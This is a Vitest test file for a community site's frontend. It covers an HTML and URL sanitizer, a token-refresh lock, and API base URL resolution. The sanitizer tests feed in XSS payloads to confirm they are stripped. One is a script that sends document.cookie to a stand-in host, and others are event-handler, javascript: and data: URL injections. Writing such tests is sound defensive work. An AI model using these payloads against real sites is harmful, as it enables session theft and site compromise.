import { describe, expect, it, vi, beforeEach, afterEach } from 'vitest';
import { sanitizeClientHtml, sanitizeSafeHref } from '../lib/sanitize';

describe('Frontend XSS & URL Sanitization Security', () => {
  it('strips script, style, iframe, event handlers, and javascript: protocols while keeping safe markup', () => {
    const dirty = [
      '<h2>Community Notice</h2>',
      '<p onclick="alert(1)">Welcome</p>',
      '<script>fetch("https://evil.test?c="+document.cookie)</script>',
      '<svg onload="alert(1)"></svg>',
      '<img src=x onerror="alert(2)">',
      '<iframe src="https://evil.test"></iframe>',
      '<a href="javascript:alert(3)">Bad Link</a>',
      '<a href="https://babarcommunity.org/about">Official Link</a>',
    ].join('');

    const clean = sanitizeClientHtml(dirty);
    expect(clean).not.toContain('<script');
    expect(clean).not.toContain('alert(');
    expect(clean).not.toContain('onerror');
    expect(clean).not.toContain('onclick');
    expect(clean).not.toContain('onload');
    expect(clean).not.toContain('<iframe');
    expect(clean).not.toContain('javascript:');
    expect(clean).toContain('<h2>Community Notice</h2>');
    expect(clean).toContain('href="https://babarcommunity.org/about"');
    expect(clean).toContain('rel="noopener noreferrer"');
  });

  it('blocks dangerous href schemes, protocol-relative URLs, and control-character obfuscation', () => {
    expect(sanitizeSafeHref('javascript:alert(1)')).toBe('#');
    expect(sanitizeSafeHref('  JaVaScRiPt:alert(1)  ')).toBe('#');
    expect(sanitizeSafeHref('java\tscript:alert(1)')).toBe('#');
    expect(sanitizeSafeHref('data:text/html,<script>alert(1)</script>')).toBe('#');
    expect(sanitizeSafeHref('//evil.example.com/phish')).toBe('#');

    expect(sanitizeSafeHref('/about#rules')).toBe('/about#rules');
    expect(sanitizeSafeHref('https://babarcommunity.org')).toBe('https://babarcommunity.org');
    expect(sanitizeSafeHref('mailto:info@babarcommunity.org')).toBe(
      'mailto:info@babarcommunity.org',
    );
  });
});

describe('Frontend apiFetch Single-Flight Refresh Lock', () => {
  const originalFetch = globalThis.fetch;

  beforeEach(() => {
    vi.resetModules();
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
    vi.restoreAllMocks();
  });

  it('executes only one /auth/refresh request when concurrent requests receive 401', async () => {
    let callCountA = 0;
    let callCountB = 0;
    let refreshCalls = 0;

    const fetchMock = vi.fn(async (input: RequestInfo | URL) => {
      const url = String(input);
      if (url.endsWith('/auth/refresh')) {
        refreshCalls += 1;
        await new Promise((r) => setTimeout(r, 25));
        return new Response(JSON.stringify({ ok: true }), {
          status: 200,
          headers: { 'Content-Type': 'application/json' },
        });
      }
      if (url.endsWith('/members/me')) {
        callCountA += 1;
        return new Response(
          JSON.stringify(callCountA === 1 ? { message: 'Unauthorized' } : { data: { id: 'm1' } }),
          {
            status: callCountA === 1 ? 401 : 200,
            headers: { 'Content-Type': 'application/json' },
          },
        );
      }
      if (url.endsWith('/notifications')) {
        callCountB += 1;
        return new Response(
          JSON.stringify(callCountB === 1 ? { message: 'Unauthorized' } : { data: { items: [] } }),
          {
            status: callCountB === 1 ? 401 : 200,
            headers: { 'Content-Type': 'application/json' },
          },
        );
      }
      return new Response('{}', { status: 404 });
    });

    globalThis.fetch = fetchMock as typeof fetch;

    const { apiFetch } = await import('../lib/api');
    const [resA, resB] = await Promise.all([
      apiFetch<{ id: string }>('/members/me'),
      apiFetch<{ items: unknown[] }>('/notifications'),
    ]);

    expect(refreshCalls).toBe(1);
    expect(resA).toEqual({ id: 'm1' });
    expect(resB).toEqual({ items: [] });
  });

  it('never uses localhost API URL on Vercel when INTERNAL_API_URL is missing or uses proxy', async () => {
    const prevVercel = process.env.VERCEL;
    const prevNextPub = process.env.NEXT_PUBLIC_API_URL;
    const prevInternal = process.env.INTERNAL_API_URL;
    try {
      process.env.VERCEL = '1';
      process.env.NEXT_PUBLIC_API_URL = '/api/v1';
      delete process.env.INTERNAL_API_URL;
      const { resolveApiBase } = await import('../lib/api');
      expect(resolveApiBase()).toBe('');

      process.env.INTERNAL_API_URL = 'https://api.babarcommunity.org/api/v1';
      expect(resolveApiBase()).toBe('https://api.babarcommunity.org/api/v1');
    } finally {
      if (prevVercel === undefined) delete process.env.VERCEL;
      else process.env.VERCEL = prevVercel;
      if (prevNextPub === undefined) delete process.env.NEXT_PUBLIC_API_URL;
      else process.env.NEXT_PUBLIC_API_URL = prevNextPub;
      if (prevInternal === undefined) delete process.env.INTERNAL_API_URL;
      else process.env.INTERNAL_API_URL = prevInternal;
    }
  });
});
